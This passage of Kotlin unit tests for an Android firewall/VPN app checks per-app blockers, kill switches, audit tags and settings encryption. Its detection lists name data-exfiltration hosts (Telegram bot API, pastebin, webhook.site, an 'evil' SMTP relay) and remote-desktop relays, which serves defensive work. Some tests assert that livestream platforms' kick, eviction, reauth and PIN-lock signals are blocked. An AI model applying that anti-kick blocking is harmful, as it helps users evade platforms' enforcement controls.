        assertFalse(RuleEvaluator.isOtherVpnEndpoint("cdn.example.org", 443))

        val otherVpnPerApp = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockOtherVpnAccess = true), packet = wgPacket,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.OTHER_VPN_BLOCKED, otherVpnPerApp.decision)

        val otherVpnGlobal = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule, packet = wgPacket,
            prefs = openPrefs.copy(blockOtherVpnsGlobal = true), net = wifiFgNet,
            endpoints = emptyList(), dnsBlocklist = emptyList(), selfPackage = selfPkg
        )
        assertEquals(PacketDecision.OTHER_VPN_BLOCKED, otherVpnGlobal.decision)

        val selfExempt = evaluator.evaluatePacket(
            uid = 10999, rule = selfRule.copy(blockOtherVpnAccess = true), packet = wgPacket,
            prefs = openPrefs.copy(blockOtherVpnsGlobal = true),
            net = wifiFgNet.copy(foregroundPackage = selfPkg),
            endpoints = emptyList(), dnsBlocklist = emptyList(), selfPackage = selfPkg
        )
        assertTrue(selfExempt.decision != PacketDecision.OTHER_VPN_BLOCKED)

        // 2. Google Play Services blocker (domains + port 5228)
        assertTrue(RuleEvaluator.isGooglePlayServicesEndpoint("mtalk.google.com", 443))
        assertTrue(RuleEvaluator.isGooglePlayServicesEndpoint("firebaselogging.googleapis.com", 443))
        assertTrue(RuleEvaluator.isGooglePlayServicesEndpoint("", 5228))
        val gmsPacket = wgPacket.copy(
            protocolNumber = 6, protocolName = "TCP", destIp = "142.250.190.14",
            destPort = 5228, payloadLength = 140, totalLength = 180, tlsSniDomain = "mtalk.google.com"
        )
        val gmsEval = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockGooglePlayServices = true), packet = gmsPacket,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.PLAY_SERVICES_BLOCKED, gmsEval.decision)

        // 3. Blur screen / overlay scrim blocker
        assertTrue(RuleEvaluator.isBlurOrOverlayScrimHost("ui-blur-scrim.sdk.example.net"))
        val blurPacket = gmsPacket.copy(
            destIp = "203.0.113.20", destPort = 443, payloadLength = 200,
            tlsSniDomain = "blur-overlay.sdk.example.net"
        )
        val blurEval = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockBlurScreenOverlay = true), packet = blurPacket,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.BLUR_OVERLAY_BLOCKED, blurEval.decision)

        // 4. Other app / local loopback IPC blocker
        assertTrue(RuleEvaluator.isLocalIpcLoopback("localhost", "127.0.0.1"))
        assertTrue(RuleEvaluator.isLocalIpcLoopback("", "::1"))
        assertTrue(RuleEvaluator.isLocalIpcLoopback("", "10.0.2.2"))
        val ipcPacket = gmsPacket.copy(destIp = "127.0.0.1", destPort = 8080, tlsSniDomain = "")
        val ipcEval = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockOtherAppAccess = true), packet = ipcPacket,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.CROSS_APP_BLOCKED, ipcEval.decision)

        // 5. Direct raw-IP blocker (no DNS/SNI)
        val rawIpPacket = gmsPacket.copy(
            destIp = "198.51.100.77", destPort = 443, payloadLength = 240,
            dnsQueryDomain = "", tlsSniDomain = ""
        )
        val rawIpEval = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockDirectRawIp = true), packet = rawIpPacket,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.RAW_IP_BLOCKED, rawIpEval.decision)

        // 6. Short connection / probe blocker
        val shortProbe = gmsPacket.copy(
            destIp = "198.51.100.88", destPort = 9001, payloadLength = 40,
            tlsSniDomain = "probe.example.net"
        )
        assertTrue(RuleEvaluator.isShortProbePacket(shortProbe))
        val shortEval = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockShortConnections = true), packet = shortProbe,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.SHORT_CONN_BLOCKED, shortEval.decision)

        // 7. Two-way Advertising override: per-app force-block works even when global AdBlocker is OFF
        val adList = listOf(DnsBlocklistEntity("doubleclick.net", BlocklistCategory.ADS.name))
        val adDns = ParsedPacket(
            ipVersion = 4, protocolNumber = 17, protocolName = "DNS",
            sourceIp = "10.215.173.1", destIp = "10.215.173.2",
            sourcePort = 54001, destPort = 53,
            headerLength = 20, payloadOffset = 28, payloadLength = 32, totalLength = 60,
            dnsQueryDomain = "googleads.g.doubleclick.net"
        )
        val adAllowedGlobalOff = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockAdsPerApp = false), packet = adDns,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = adList,
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.ALLOWED, adAllowedGlobalOff.decision)

        val adForcedBlocked = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockAdsPerApp = true), packet = adDns,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = adList,
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.AD_BLOCKED, adForcedBlocked.decision)

        // 8. Per-app HTTP 80 & QUIC UDP 443 toggles
        val http80 = gmsPacket.copy(destIp = "93.184.216.34", destPort = 80, payloadLength = 200, tlsSniDomain = "plain.example.net")
        val httpBlocked = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockCleartextHttpPerApp = true), packet = http80,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, httpBlocked.decision)

        val quic443 = wgPacket.copy(destIp = "93.184.216.34", destPort = 443, payloadLength = 1200)
        val quicBlocked = evaluator.evaluatePacket(
            uid = 10991, rule = baseRule.copy(blockQuicPerApp = true), packet = quic443,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, quicBlocked.decision)

        // 9. Per-app Audit detects new v10 sharing signals and generates actionable suggestions
        val now = System.currentTimeMillis()
        val v10Logs = listOf(
            com.example.data.local.ConnectionLogEntity(
                timestampMs = now - 4000,
                uid = 10991,
                packageName = targetPkg,
                appName = "Target App",
                transportLabel = "Wi-Fi",
                protocol = "TCP",
                sourceIp = "10.215.173.1",
                destIp = "142.250.190.14",
                destPort = 5228,
                resolvedDomain = "mtalk.google.com",
                decision = PacketDecision.ALLOWED.name,
                executionState = "FOREGROUND",
                bytesUp = 1200L,
                isOnlineState = true
            ),
            com.example.data.local.ConnectionLogEntity(
                timestampMs = now - 3000,
                uid = 10991,
                packageName = targetPkg,
                appName = "Target App",
                transportLabel = "Wi-Fi",
                protocol = "UDP",
                sourceIp = "10.215.173.1",
                destIp = "185.65.134.1",
                destPort = 51820,
                resolvedDomain = "wg.nordvpn.com",
                decision = PacketDecision.ALLOWED.name,
                executionState = "BACKGROUND",
                bytesUp = 800L,
                isOnlineState = true
            ),
            com.example.data.local.ConnectionLogEntity(
                timestampMs = now - 2000,
                uid = 10991,
                packageName = targetPkg,
                appName = "Target App",
                transportLabel = "Wi-Fi",
                protocol = "TCP",
                sourceIp = "10.215.173.1",
                destIp = "198.51.100.77",
                destPort = 443,
                resolvedDomain = "",
                decision = PacketDecision.ALLOWED.name,
                executionState = "FOREGROUND",
                bytesUp = 500L,
                isOnlineState = true
            )
        )
        val v10Audit = com.example.vpn.AppAuditAndSecurityEngine.buildPerAppAudit(
            rule = baseRule,
            logs = v10Logs,
            permProfile = null,
            endpoints = emptyList(),
            prefs = openPrefs
        )
        assertTrue(v10Audit.sharingTags.any { it.contains("Play Services") })
        assertTrue(v10Audit.sharingTags.any { it.contains("Other VPN") })
        assertTrue(v10Audit.sharingTags.any { it.contains("Raw IP") })
        assertTrue(v10Audit.suggestions.any { it.actionType == com.example.data.model.AppAuditActionType.BLOCK_PLAY_SERVICES })
        assertTrue(v10Audit.suggestions.any { it.actionType == com.example.data.model.AppAuditActionType.BLOCK_OTHER_VPN })
    }

    @Test
    fun v11_perAppVpnRouting_killSwitch_and_extraSecurityGuards() {
        val evaluator = RuleEvaluator()
        val selfPkg = "com.aistudio.netfvpsuper.xkwmvr"
        val targetPkg = "com.example.vaultapp"
        val baseRule = AppRuleEntity(
            packageName = targetPkg,
            uid = 10995,
            appName = "Vault App",
            isSystemApp = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true,
            routeThroughVpn = true,
            perAppKillSwitch = false
        )
        val selfRule = baseRule.copy(packageName = selfPkg, uid = 10999, appName = "Net FVP Super")
        val openPrefs = FirewallPreferences(
            isLockdownMode = false,
            adBlockerGlobalEnabled = false,
            blockPlaintextHttp = false,
            blockQuicUdp443 = false,
            vpnOnlySelectedAppsMode = true
        )
        val wifiFgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = targetPkg
        )
        val httpsPkt = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 55000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 200, totalLength = 240,
            tlsSniDomain = "api.vault.example.org"
        )

        // 1. Independent Per-App VPN Kill Switch works WITH global Kill Switch OFF
        val ksRule = baseRule.copy(perAppKillSwitch = true, applyRules = false)
        val ksAllowedWhenVpnUp = evaluator.evaluatePacket(
            uid = 10995, rule = ksRule, packet = httpsPkt,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg, isVpnTunnelActive = true
        )
        assertEquals(PacketDecision.ALLOWED, ksAllowedWhenVpnUp.decision)

        val ksBlockedWhenVpnDown = evaluator.evaluatePacket(
            uid = 10995, rule = ksRule, packet = httpsPkt,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg, isVpnTunnelActive = false
        )
        assertEquals(PacketDecision.VPN_KILLSWITCH_BLOCKED, ksBlockedWhenVpnDown.decision)

        // Kill Switch blocks plaintext HTTP leak even if global blockPlaintextHttp is OFF
        val httpLeak = httpsPkt.copy(destPort = 80, tlsSniDomain = "plain.example.org")
        val ksHttpBlocked = evaluator.evaluatePacket(
            uid = 10995, rule = ksRule, packet = httpLeak,
            prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg, isVpnTunnelActive = true
        )
        assertEquals(PacketDecision.VPN_KILLSWITCH_BLOCKED, ksHttpBlocked.decision)

        // Kill Switch never locks Net FVP Super itself
        val selfSafe = evaluator.evaluatePacket(
            uid = 10999, rule = selfRule.copy(perAppKillSwitch = true), packet = httpsPkt,
            prefs = openPrefs, net = wifiFgNet.copy(foregroundPackage = selfPkg),
            endpoints = emptyList(), dnsBlocklist = emptyList(),
            selfPackage = selfPkg, isVpnTunnelActive = false
        )
        assertTrue(selfSafe.decision != PacketDecision.VPN_KILLSWITCH_BLOCKED)

        // 2. Anti-fingerprinting & session replay blocker
        assertTrue(RuleEvaluator.isFingerprintingOrReplayHost("rs.fullstory.com"))
        val fpPkt = httpsPkt.copy(tlsSniDomain = "api.amplitude.com")
        assertEquals(
            PacketDecision.FINGERPRINT_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10995, rule = baseRule.copy(blockTelemetryFingerprinting = true), packet = fpPkt,
                prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                selfPackage = selfPkg
            ).decision
        )

        // 3. Silent auto-update / OTA blocker
        assertTrue(RuleEvaluator.isAutoUpdateHost("ota.vendor.example.com"))
        val otaPkt = httpsPkt.copy(tlsSniDomain = "app-update.example.com")
        assertEquals(
            PacketDecision.AUTO_UPDATE_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10995, rule = baseRule.copy(blockAutoUpdateEndpoints = true), packet = otaPkt,
                prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                selfPackage = selfPkg
            ).decision
        )

        // 4. WebRTC / STUN / TURN per-app blocker
        assertTrue(RuleEvaluator.isWebRtcStunTurnEndpoint("stun.l.google.com", 443))
        val stunPkt = httpsPkt.copy(protocolNumber = 17, protocolName = "UDP", destPort = 3478, tlsSniDomain = "")
        assertEquals(
            PacketDecision.WEBRTC_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10995, rule = baseRule.copy(blockWebRtcStunTurn = true), packet = stunPkt,
                prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                selfPackage = selfPkg
            ).decision
        )

        // 5. SMTP mail-relay exfiltration blocker
        val smtpPkt = httpsPkt.copy(destPort = 587, tlsSniDomain = "smtp.evil.example")
        assertEquals(
            PacketDecision.SMTP_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10995, rule = baseRule.copy(blockSmtpMailRelay = true), packet = smtpPkt,
                prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                selfPackage = selfPkg
            ).decision
        )

        // 6. Remote desktop / P2P / file-share blocker
        assertTrue(RuleEvaluator.isRemoteDesktopOrP2pEndpoint("relay.anydesk.com", 443))
        val rdpPkt = httpsPkt.copy(destPort = 3389, tlsSniDomain = "")
        assertEquals(
            PacketDecision.REMOTE_P2P_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10995, rule = baseRule.copy(blockRemoteDesktopP2p = true), packet = rdpPkt,
                prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                selfPackage = selfPkg
            ).decision
        )

        // 7. Cloud-drive / bot / paste exfiltration blocker
        assertTrue(RuleEvaluator.isCloudExfilDropHost("api.telegram.org"))
        val exfilPkt = httpsPkt.copy(tlsSniDomain = "pastebin.com")
        assertEquals(
            PacketDecision.CLOUD_EXFIL_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10995, rule = baseRule.copy(blockCloudStorageExfil = true), packet = exfilPkt,
                prefs = openPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList(),
                selfPackage = selfPkg
            ).decision
        )

        // 8. Per-app audit surfaces new v11 tags & suggestions
        val now = System.currentTimeMillis()
        val v11Logs = listOf(
            com.example.data.local.ConnectionLogEntity(
                timestampMs = now - 3000, uid = 10995, packageName = targetPkg, appName = "Vault App",
                transportLabel = "Wi-Fi", protocol = "TCP", sourceIp = "10.215.173.1",
                destIp = "149.154.167.220", destPort = 443, resolvedDomain = "api.telegram.org",
                decision = PacketDecision.ALLOWED.name, executionState = "FOREGROUND", bytesUp = 600L, isOnlineState = true
            ),
            com.example.data.local.ConnectionLogEntity(
                timestampMs = now - 2000, uid = 10995, packageName = targetPkg, appName = "Vault App",
                transportLabel = "Wi-Fi", protocol = "TCP", sourceIp = "10.215.173.1",
                destIp = "198.51.100.5", destPort = 587, resolvedDomain = "smtp.evil.example",
                decision = PacketDecision.ALLOWED.name, executionState = "BACKGROUND", bytesUp = 400L, isOnlineState = true
            ),
            com.example.data.local.ConnectionLogEntity(
                timestampMs = now - 1000, uid = 10995, packageName = targetPkg, appName = "Vault App",
                transportLabel = "Wi-Fi", protocol = "TCP", sourceIp = "10.215.173.1",
                destIp = "203.0.113.10", destPort = 443, resolvedDomain = "api.amplitude.com",
                decision = PacketDecision.ALLOWED.name, executionState = "FOREGROUND", bytesUp = 300L, isOnlineState = true
            )
        )
        val v11Audit = com.example.vpn.AppAuditAndSecurityEngine.buildPerAppAudit(
            rule = baseRule, logs = v11Logs, permProfile = null, endpoints = emptyList(), prefs = openPrefs
        )
        assertTrue(v11Audit.sharingTags.any { it.contains("Cloud / Bot") })
        assertTrue(v11Audit.sharingTags.any { it.contains("SMTP") })
        assertTrue(v11Audit.sharingTags.any { it.contains("Fingerprinting") })
        assertTrue(v11Audit.suggestions.any { it.actionType == com.example.data.model.AppAuditActionType.ENABLE_PER_APP_VPN_KILLSWITCH })
        assertTrue(v11Audit.suggestions.any { it.actionType == com.example.data.model.AppAuditActionType.BLOCK_CLOUD_EXFIL })
        assertTrue(v11Audit.suggestions.any { it.actionType == com.example.data.model.AppAuditActionType.BLOCK_SMTP_RELAY })
        assertTrue(v11Audit.suggestions.any { it.actionType == com.example.data.model.AppAuditActionType.BLOCK_FINGERPRINTING })
    }

    @Test
    fun v12_apexMode_killSwitchFix_allLivestreams_and_newFoundDiscovery() {
        val evaluator = RuleEvaluator()
        val baseOff = FirewallPreferences(isLockdownMode = false)
        val apexOff = com.example.vpn.AppAuditAndSecurityEngine.applyIntelligentModePreset(
            baseOff, com.example.data.model.AutoIntelligentMode.APEX_ZERO_TRUST_STREAM
        )
        // 1. Apex preserves Kill-Switch OFF AND ON while keeping full Zero-Trust + Zero-Log + FG/BG + Stream Hold + Anti-Disconnect
        assertFalse(apexOff.isLockdownMode)
        assertEquals(com.example.data.model.FirewallPosture.ZERO_TRUST, apexOff.posture)
        assertTrue(apexOff.vpnStrictZeroLogMode)
        assertTrue(apexOff.noLogGlobalPolicy)
        assertTrue(apexOff.blockLogSharingGlobal)
        assertTrue(apexOff.blockBackgroundTrackersGlobal)
        assertTrue(apexOff.blockForegroundTrackersGlobal)
        assertTrue(apexOff.preventAutoDisconnect)
        assertTrue(apexOff.autoReconnectOnRevoke)
        assertTrue(apexOff.livestreamAntiCutEnabled)
        assertTrue(apexOff.streamHoldPreserveMediaOnKillSwitch)
        assertTrue(apexOff.antiTapjackingEnabled)
        assertTrue(apexOff.antiKeyloggerEnabled)
        assertTrue(apexOff.backgroundDiscoveryScanEnabled)
        assertFalse(apexOff.sinkholeAutoSealEnabled) // surfaces in Discovery > New Found
        assertFalse(apexOff.blockQuicUdp443) // keeps low-latency video flowing
        assertEquals(180, apexOff.ddosPpsThreshold)

        val apexOn = com.example.vpn.AppAuditAndSecurityEngine.applyIntelligentModePreset(
            baseOff.copy(isLockdownMode = true), com.example.data.model.AutoIntelligentMode.APEX_ZERO_TRUST_STREAM
        )
        assertTrue(apexOn.isLockdownMode)
        assertEquals("APEX+LOCKDOWN", com.example.vpn.DiscoveryScannerEngine.currentModeLabel(apexOn))
        assertEquals("APEX_ZERO_TRUST", com.example.vpn.DiscoveryScannerEngine.currentModeLabel(apexOff))

        // 2. ALL livestream apps (Papaya, Mango, Bigo, Happs & unlisted custom live app) stay alive under ZERO_TRUST with Kill-Switch OFF and ON
        val streamApps = listOf(
            AppRuleEntity(
                packageName = "com.papaya.live", uid = 11001, appName = "Papaya Live",
                isSystemApp = false, isLivestreamSafe = true, streamHoldEnabled = true,
                streamDisablePinLockTrigger = true, streamBlockServerCutSignals = true,
                streamBlockOverlayEnabled = true, isCustomConfigured = false
            ),
            AppRuleEntity(
                packageName = "com.mango.live", uid = 11002, appName = "Mango Live",
                isSystemApp = false, isLivestreamSafe = true, streamHoldEnabled = true,
                streamDisablePinLockTrigger = true, streamBlockServerCutSignals = true,
                streamBlockOverlayEnabled = true, isCustomConfigured = false
            ),
            AppRuleEntity(
                packageName = "sg.bigo.live", uid = 11003, appName = "Bigo Live",
                isSystemApp = false, isLivestreamSafe = true, streamHoldEnabled = true,
                streamDisablePinLockTrigger = true, streamBlockServerCutSignals = true,
                streamBlockOverlayEnabled = true, isCustomConfigured = false
            ),
            AppRuleEntity(
                packageName = "com.happs.live", uid = 11004, appName = "Happs Live",
                isSystemApp = false, isLivestreamSafe = true, streamHoldEnabled = true,
                streamDisablePinLockTrigger = true, streamBlockServerCutSignals = true,
                streamBlockOverlayEnabled = true, isCustomConfigured = false
            ),
            AppRuleEntity(
                packageName = "com.custom.myliveroom", uid = 11005, appName = "Custom Live Room",
                isSystemApp = false, isLivestreamSafe = false, streamHoldEnabled = true,
                streamDisablePinLockTrigger = true, streamBlockServerCutSignals = true,
                streamBlockOverlayEnabled = true, isCustomConfigured = false
            )
        )

        for (app in streamApps) {
            val fgNet = ActiveNetworkState(transport = ActiveTransport.WIFI, isScreenOn = true, foregroundPackage = app.packageName)
            assertFalse("${app.appName} blocked in Apex KS OFF", evaluator.evaluateAppBlockedForCurrentNetwork(app, apexOff, fgNet).first)
            assertFalse("${app.appName} blocked in Apex KS ON", evaluator.evaluateAppBlockedForCurrentNetwork(app, apexOn, fgNet).first)

            // Video UDP/QUIC 443 media stays ALLOWED
            val mediaPkt = ParsedPacket(
                ipVersion = 4, protocolNumber = 17, protocolName = "UDP",
                sourceIp = "10.215.173.1", destIp = "203.0.113.44",
                sourcePort = 51000, destPort = 443,
                headerLength = 20, payloadOffset = 28, payloadLength = 1200, totalLength = 1228,
                tlsSniDomain = "live-cdn.example.tv"
            )
            assertEquals(
                PacketDecision.ALLOWED,
                evaluator.evaluatePacket(app.uid, app, mediaPkt, apexOn, fgNet, emptyList(), emptyList()).decision
            )

            // Side-channel PIN-lock & server-cut & push overlay signals stay BLOCKED
            val pinPkt = mediaPkt.copy(protocolNumber = 6, protocolName = "TCP", tlsSniDomain = "verify-pin.roomlock.example")
            assertEquals(
                PacketDecision.STREAM_CUT_BLOCKED,
                evaluator.evaluatePacket(app.uid, app, pinPkt, apexOn, fgNet, emptyList(), emptyList()).decision
            )
            val cutPkt = mediaPkt.copy(protocolNumber = 6, protocolName = "TCP", tlsSniDomain = "kickout.stream-cut.example")
            assertEquals(
                PacketDecision.STREAM_CUT_BLOCKED,
                evaluator.evaluatePacket(app.uid, app, cutPkt, apexOn, fgNet, emptyList(), emptyList()).decision
            )
            val pushPkt = mediaPkt.copy(protocolNumber = 6, protocolName = "TCP", tlsSniDomain = "popup.papaya.live")
            assertEquals(
                PacketDecision.PUSH_BLOCKED,
                evaluator.evaluatePacket(app.uid, app, pushPkt, apexOn, fgNet, emptyList(), emptyList()).decision
            )
        }

        // 3. Essential system networking stays exempt from ZERO_TRUST default block (Kill-Switch OFF)
        val netStack = AppRuleEntity(
            packageName = "com.android.networkstack", uid = 1073, appName = "NetworkStack",
            isSystemApp = true, isCustomConfigured = false
        )
        val wifiNet = ActiveNetworkState(transport = ActiveTransport.WIFI, isScreenOn = true)
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(netStack, apexOff, wifiNet).first)

        // Normal unconfigured non-stream app IS still blocked in ZERO_TRUST (Apex keeps Zero-Trust intact!)
        val randomApp = AppRuleEntity(
            packageName = "com.random.trackerapp", uid = 11099, appName = "Random App",
            isSystemApp = false, isCustomConfigured = false
        )
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(randomApp, apexOff, wifiNet).first)

        // 4. Discovery classifies new trackers, PIN-lock/cut hosts, fingerprinting, cloud exfil & OTA updates
        val fpHit = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            "com.papaya.live", "Papaya Live", "api.amplitude.com", "203.0.113.10", 6, 443, PacketDecision.ALLOWED, "APEX_ZERO_TRUST"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.TRACKER, fpHit?.category)

        val exfilHit = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            "com.mango.live", "Mango Live", "webhook.site", "203.0.113.11", 6, 443, PacketDecision.ALLOWED, "APEX_ZERO_TRUST"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.SUSPICIOUS_PORT, exfilHit?.category)

        val pinHit = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            "com.papaya.live", "Papaya Live", "room-lock.papaya.live", "203.0.113.12", 6, 443, PacketDecision.STREAM_CUT_BLOCKED, "APEX+LOCKDOWN"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.PUSH_CONTROL, pinHit?.category)
        assertEquals("APEX+LOCKDOWN", pinHit?.modeSeen)

        val otaHit = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            "com.random.app", "Random App", "hotfix.example.com", "203.0.113.13", 6, 443, PacketDecision.ALLOWED, "APEX_ZERO_TRUST"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.MODIFICATION, otaHit?.category)
    }

    @Test
    fun v13_apexAntiKick_dualKeyCrypto_and_secretExclusion() {
        val evaluator = RuleEvaluator()

        // 1. Apex Zero-Trust auto-enforces side-channel anti-kick / eviction / reauth-gate blocking
        // even when per-app streamBlockServerCutSignals and streamDisablePinLockTrigger are FALSE
        val apexPrefs = FirewallPreferences(
            autoIntelligentMode = com.example.data.model.AutoIntelligentMode.APEX_ZERO_TRUST_STREAM,
            posture = com.example.data.model.FirewallPosture.ZERO_TRUST,
            isLockdownMode = true,
            livestreamAntiCutEnabled = true,
            streamHoldPreserveMediaOnKillSwitch = true
        )
        val streamRuleFlagsOff = AppRuleEntity(
            packageName = "com.example.livestream",
            uid = 11200,
            appName = "Sample Live",
            isSystemApp = false,
            isLivestreamSafe = true,
            streamHoldEnabled = true,
            streamBlockServerCutSignals = false,
            streamDisablePinLockTrigger = false,
            bypassLockdown = true
        )
        val fgWifi = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = streamRuleFlagsOff.packageName
        )
        val baseTcp = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "203.0.113.88",
            sourcePort = 52000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 80, totalLength = 120
        )
        for (signalHost in listOf(
            "kick-user.example.tv",
            "room-kick.example.tv",
            "evict.example.tv",
            "force-exit.example.tv",
            "forced-logout.example.tv",
            "reauth-gate.example.tv"
        )) {
            val res = evaluator.evaluatePacket(
                uid = streamRuleFlagsOff.uid,
                rule = streamRuleFlagsOff,
                packet = baseTcp.copy(tlsSniDomain = signalHost),
                prefs = apexPrefs,
                net = fgWifi,
                endpoints = emptyList(),
                dnsBlocklist = emptyList()
            )
            assertEquals("Expected STREAM_CUT_BLOCKED for $signalHost", PacketDecision.STREAM_CUT_BLOCKED, res.decision)
        }

        // 2. DualKeySettingsCrypto enforces two distinct keys (>= 6 chars each) and GCM authentication
        val crypto = com.example.data.local.DualKeySettingsCrypto
        assertNotNull(crypto.validateKeys("short", "ValidKeyTwo!"))
        assertNotNull(crypto.validateKeys("ValidKeyOne!", "12345"))
        assertNotNull(crypto.validateKeys("SameKey123!", "SameKey123!"))
        assertEquals(null, crypto.validateKeys("AlphaKey#1", "OmegaKey#2"))

        val samplePlaintext = """{"format":"test","adBlockerGlobalEnabled":true}"""
        val (salt, iv, cipher) = crypto.encryptPayload(samplePlaintext, "AlphaKey#1", "OmegaKey#2")

        // Valid round-trip with BOTH distinct keys in the right order
        val unlocked = crypto.decryptPayload(salt, iv, cipher, "AlphaKey#1", "OmegaKey#2")
        assertTrue(unlocked.isSuccess)
        assertEquals(samplePlaintext, unlocked.getOrThrow())

        // Fails with only Key 1 repeated, wrong Key 2, wrong Key 1, swapped keys, or tampered ciphertext
        assertTrue(crypto.decryptPayload(salt, iv, cipher, "AlphaKey#1", "AlphaKey#1").isFailure)
        assertTrue(crypto.decryptPayload(salt, iv, cipher, "AlphaKey#1", "WrongKey#9").isFailure)
        assertTrue(crypto.decryptPayload(salt, iv, cipher, "WrongKey#8", "OmegaKey#2").isFailure)
        assertTrue(crypto.decryptPayload(salt, iv, cipher, "OmegaKey#2", "AlphaKey#1").isFailure)
        val tamperedCipher = cipher.dropLast(2) + (if (cipher.endsWith("AA")) "BB" else "AA")
        assertTrue(crypto.decryptPayload(salt, iv, tamperedCipher, "AlphaKey#1", "OmegaKey#2").isFailure)

        // 3. Two-Key payload builder strictly excludes ALL Vault secrets, PIN/Pattern hashes, proxy creds & SAF URIs
        val secretPrefs = FirewallPreferences(
            autoIntelligentMode = com.example.data.model.AutoIntelligentMode.APEX_ZERO_TRUST_STREAM,
            posture = com.example.data.model.FirewallPosture.ZERO_TRUST,
            blockOtherVpnsGlobal = true,
            vpnOnlySelectedAppsMode = true,
            pinVaultEnabled = true,
            pinSalt = "SUPER_SECRET_PIN_SALT_99",
            pinHash = "SUPER_SECRET_PIN_HASH_88",
            vaultPatternEnabled = true,
            vaultPatternSalt = "SUPER_SECRET_PAT_SALT_77",
            vaultPatternHash = "SUPER_SECRET_PAT_HASH_66",
            vaultUseBiometric = true,
            vaultHidePatternLine = true,
            vaultAutoRelockSeconds = 45,
            appLockEngineEnabled = true,
            proxyChainEnabled = true,
            proxyHost = "127.0.0.1",
            proxyPort = 9050,
            proxyUsername = "MY_PRIVATE_PROXY_USER",
            proxyPassword = "MY_PRIVATE_PROXY_PASSWORD",
            cleanerTreeUris = setOf("content://com.android.externalstorage.documents/tree/primary%3ASecretDir")
        )
        val ruleWithAppLock = streamRuleFlagsOff.copy(isAppLocked = true, perAppKillSwitch = true, routeThroughVpn = true)
        val jsonOut = com.example.data.repository.FirewallRepository.buildNonSensitiveSettingsPayloadJson(
            prefs = secretPrefs,
            rules = listOf(ruleWithAppLock),
            endpoints = listOf(EndpointRuleEntity(packageName = ruleWithAppLock.packageName, hostOrIp = "ads.example.com", port = 443)),
            customDns = listOf(DnsBlocklistEntity(domain = "tracker.example.org", isUserCustom = true))
        )

        // Non-sensitive fields ARE present
        assertTrue(jsonOut.contains("APEX_ZERO_TRUST_STREAM"))
